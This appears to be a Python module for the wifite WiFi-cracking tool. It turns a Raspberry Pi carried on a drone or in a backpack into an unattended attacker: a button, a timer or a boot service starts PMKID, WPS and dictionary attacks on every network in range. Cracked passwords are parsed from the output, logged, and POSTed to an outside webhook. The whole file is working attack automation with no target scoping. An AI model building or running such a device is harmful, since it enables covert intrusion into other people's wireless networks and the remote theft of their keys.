#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
headless_mode.py — Drone/Pi Headless Daemon with GPIO Button Trigger

Strips out the terminal UI and runs wifite as a daemon process, optimized for:
  - Raspberry Pi Zero W / Pi 4
  - Embedded in a drone, backpack, or WiFi Pineapple
  - Triggered by a physical GPIO button or timer
  - Results logged to file + dashboard (web/webhook)
  - Auto-restarts on crash (daemon supervisor)

GPIO wiring:
  PIN 17 → START button
  PIN 27 → STOP button
  PIN 22 → STATUS LED (green = running, red = stopped)
  PIN 23 → SUCCESS LED (lights when password cracked)

Usage modes:
  python -m wifite --headless                    # Run as daemon immediately
  python -m wifite --headless --gpio             # Wait for button press
  python -m wifite --headless --timer 300        # Auto-start after 5 min
  python -m wifite --headless --webhook URL      # POST results to webhook

  # On Pi, run at boot:
  sudo systemctl enable wifite-headless
"""

import os
import sys
import time
import signal
import logging
import json
import threading
import subprocess
from datetime import datetime
from ..config import Configuration
from ..util.color import Color
from ..util.logger import log_info, log_debug, log_warning


# ─── GPIO availability ────────────────────────────────────────────────────────
try:
    import RPi.GPIO as GPIO
    GPIO_AVAILABLE = True
except ImportError:
    GPIO_AVAILABLE = False


# GPIO pin assignments
PIN_START  = 17    # Button: start attack
PIN_STOP   = 27    # Button: stop attack
PIN_LED_STATUS  = 22  # LED: green = scanning
PIN_LED_SUCCESS = 23  # LED: success (crack)
PIN_DEBOUNCE_MS = 300 # Debounce time in ms

# ─── Headless logging ─────────────────────────────────────────────────────────
HEADLESS_LOG = os.path.expanduser('~/.wifite/headless.log')
RESULTS_LOG  = os.path.expanduser('~/.wifite/headless_results.jsonl')


class GPIOController:
    """Raspberry Pi GPIO manager for physical button/LED control."""

    def __init__(self):
        self.available = GPIO_AVAILABLE
        self._callbacks = {}

        if not self.available:
            log_warning('GPIO', 'RPi.GPIO not available — running in no-GPIO mode')
            return

        GPIO.setmode(GPIO.BCM)
        GPIO.setwarnings(False)

        # Setup output pins (LEDs)
        GPIO.setup(PIN_LED_STATUS, GPIO.OUT, initial=GPIO.LOW)
        GPIO.setup(PIN_LED_SUCCESS, GPIO.OUT, initial=GPIO.LOW)

        # Setup input pins (buttons) with pull-up resistors
        GPIO.setup(PIN_START, GPIO.IN, pull_up_down=GPIO.PUD_UP)
        GPIO.setup(PIN_STOP,  GPIO.IN, pull_up_down=GPIO.PUD_UP)

        log_info('GPIO', 'GPIO initialized (BCM mode)')

    def on_start_button(self, callback):
        """Register callback for START button press."""
        if not self.available:
            return
        GPIO.add_event_detect(
            PIN_START, GPIO.FALLING,
            callback=lambda _: callback(),
            bouncetime=PIN_DEBOUNCE_MS
        )
        self._callbacks['start'] = callback

    def on_stop_button(self, callback):
        """Register callback for STOP button press."""
        if not self.available:
            return
        GPIO.add_event_detect(
            PIN_STOP, GPIO.FALLING,
            callback=lambda _: callback(),
            bouncetime=PIN_DEBOUNCE_MS
        )
        self._callbacks['stop'] = callback

    def set_status_led(self, on):
        if self.available:
            GPIO.output(PIN_LED_STATUS, GPIO.HIGH if on else GPIO.LOW)

    def set_success_led(self, on):
        if self.available:
            GPIO.output(PIN_LED_SUCCESS, GPIO.HIGH if on else GPIO.LOW)

    def blink_success(self, times=5):
        """Blink the success LED N times to signal a crack."""
        if not self.available:
            return
        for _ in range(times):
            GPIO.output(PIN_LED_SUCCESS, GPIO.HIGH)
            time.sleep(0.3)
            GPIO.output(PIN_LED_SUCCESS, GPIO.LOW)
            time.sleep(0.2)

    def cleanup(self):
        if self.available:
            GPIO.cleanup()


class HeadlessDaemon:
    """
    Runs wifite as a headless daemon, optionally triggered by GPIO button.
    Suitable for drone/Pi deployment where no keyboard/screen is present.
    """

    def __init__(self, gpio=False, webhook_url=None, timer_delay=0,
                 log_file=HEADLESS_LOG, results_file=RESULTS_LOG):
        self.gpio = gpio
        self.webhook_url = webhook_url
        self.timer_delay = timer_delay
        self.log_file = log_file
        self.results_file = results_file
        self.gpio_ctrl = GPIOController() if gpio else None
        self._running = False
        self._started = False
        self._results = []

        os.makedirs(os.path.dirname(log_file), exist_ok=True)
        self._setup_logging()

    def _setup_logging(self):
        """Configure file-based logging for headless operation."""
        logging.basicConfig(
            level=logging.INFO,
            format='%(asctime)s [%(levelname)s] %(name)s: %(message)s',
            handlers=[
                logging.FileHandler(self.log_file),
                logging.StreamHandler(sys.stdout),
            ]
        )

    # ──────────────────────────────────────────────────────────────────────────
    # Daemon control
    # ──────────────────────────────────────────────────────────────────────────

    def start(self):
        """
        Start the headless daemon.
        - If GPIO mode: wait for button press
        - If timer: wait N seconds then auto-start
        - Otherwise: start immediately
        """
        log_info('Headless', 'Daemon starting')
        self._setup_signal_handlers()

        if self.gpio and self.gpio_ctrl:
            self._start_gpio_mode()
        elif self.timer_delay > 0:
            self._start_timer_mode()
        else:
            self._run_scan()

    def _start_gpio_mode(self):
        """Wait for physical button press to start."""
        log_info('Headless', 'GPIO mode: waiting for START button (PIN 17)')
        self.gpio_ctrl.set_status_led(False)
        print(f'[Headless] GPIO mode active — press START button (PIN {PIN_START}) to begin')

        self.gpio_ctrl.on_start_button(self._gpio_start_triggered)
        self.gpio_ctrl.on_stop_button(self.stop)

        # Keep main thread alive
        try:
            while not self._started:
                time.sleep(0.1)
            self._run_scan()
        except KeyboardInterrupt:
            self.stop()
        finally:
            if self.gpio_ctrl:
                self.gpio_ctrl.cleanup()

    def _gpio_start_triggered(self):
        """Called when START GPIO button is pressed."""
        log_info('Headless', 'GPIO START button pressed!')
        self._started = True
        if self.gpio_ctrl:
            self.gpio_ctrl.set_status_led(True)

    def _start_timer_mode(self):
        """Auto-start after timer_delay seconds."""
        log_info('Headless', f'Timer mode: starting in {self.timer_delay}s')
        print(f'[Headless] Auto-starting in {self.timer_delay} seconds...')
        time.sleep(self.timer_delay)
        self._run_scan()

    def _run_scan(self):
        """Run the main wifite scan loop in headless mode."""
        from ..util import scanner
        self._running = True
        log_info('Headless', 'Scan started')

        if self.gpio_ctrl:
            self.gpio_ctrl.set_status_led(True)

        try:
            # Run wifite with auto-attack mode (no user interaction)
            self._run_wifite_subprocess()
        except Exception as e:
            log_warning('Headless', f'Scan error: {e}')
        finally:
            self._running = False
            if self.gpio_ctrl:
                self.gpio_ctrl.set_status_led(False)

    def _run_wifite_subprocess(self):
        """Launch wifite as a subprocess in batch/auto mode."""
        cmd = [
            sys.executable, '-m', 'wifite',
            '--kill',           # Kill interfering processes
            '--no-deauth',      # Use clientless attacks only (drone-safe)
            '--pmkid',          # Prioritize PMKID
            '--wps',            # Try WPS
            '--skip-decloaked', # Skip deauth of hidden networks
        ]

        if Configuration.wordlist:
            cmd += ['--dict', Configuration.wordlist]

        if Configuration.interface:
            cmd += ['-i', Configuration.interface]

        log_info('Headless', f'Launching: {" ".join(cmd)}')

        proc = subprocess.Popen(
            cmd,
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            text=True, bufsize=1
        )

        # Stream output to log file, parse for results
        for line in proc.stdout:
            line = line.rstrip()
            self._process_output_line(line)
            logging.info(line)

        proc.wait()
        log_info('Headless', f'wifite exited with code {proc.returncode}')

    def _process_output_line(self, line):
        """Parse wifite output for cracked passwords."""
        import re
        # Look for crack success lines
        crack_match = re.search(
            r'(?:cracked|found|password).*?(?P<essid>\S+).*?(?P<key>[^\s]{8,})',
            line, re.IGNORECASE
        )
        if crack_match or 'PSK:' in line or '(PSK:' in line:
            result = {
                'time': datetime.utcnow().isoformat(),
                'line': line,
            }
            self._results.append(result)
            self._save_result(result)

            if self.gpio_ctrl:
                self.gpio_ctrl.blink_success()

            if self.webhook_url:
                self._send_webhook(result)

    def _save_result(self, result):
        """Append result to JSONL file."""
        try:
            with open(self.results_file, 'a') as f:
                f.write(json.dumps(result) + '\n')
        except Exception as e:
            log_warning('Headless', f'Result save error: {e}')

    def _send_webhook(self, result):
        """POST result to configured webhook URL."""
        try:
            from urllib.request import urlopen, Request
            import json
            body = json.dumps(result).encode()
            req = Request(self.webhook_url, data=body,
                          headers={'Content-Type': 'application/json'})
            urlopen(req, timeout=5)
            log_info('Headless', f'Webhook notified: {self.webhook_url}')
        except Exception as e:
            log_warning('Headless', f'Webhook error: {e}')

    def stop(self):
        """Stop the daemon."""
        self._running = False
        log_info('Headless', 'Daemon stopped')
        if self.gpio_ctrl:
            self.gpio_ctrl.set_status_led(False)
            self.gpio_ctrl.cleanup()

    def _setup_signal_handlers(self):
        """Handle SIGTERM/SIGINT gracefully."""
        def handler(sig, frame):
            log_info('Headless', f'Signal {sig} received — shutting down')
            self.stop()
            sys.exit(0)
        signal.signal(signal.SIGTERM, handler)
        signal.signal(signal.SIGINT, handler)


# ─── Systemd service file generator ──────────────────────────────────────────

def generate_systemd_service(interface='wlan1', wordlist='', extra_args=''):
    """Generate a systemd service file for auto-start on boot."""
    python = sys.executable
    script = f'-m wifite --headless --gpio -i {interface}'
    if wordlist:
        script += f' --dict {wordlist}'
    if extra_args:
        script += f' {extra_args}'

    service = f"""[Unit]
Description=Wifite2 Headless Auditore Daemon
After=network.target

[Service]
Type=simple
User=root
ExecStart={python} {script}
Restart=on-failure
RestartSec=10
StandardOutput=append:{HEADLESS_LOG}
StandardError=append:{HEADLESS_LOG}

[Install]
WantedBy=multi-user.target
"""
    path = '/etc/systemd/system/wifite-headless.service'
    try:
        with open(path, 'w') as f:
            f.write(service)
        print(f'[Headless] Service file written: {path}')
        print(f'[Headless] Enable with: sudo systemctl enable wifite-headless')
        print(f'[Headless] Start with:  sudo systemctl start wifite-headless')
        return path
    except PermissionError:
        print(f'[Headless] Cannot write to {path} — run as root to install service')
        print(service)
        return None
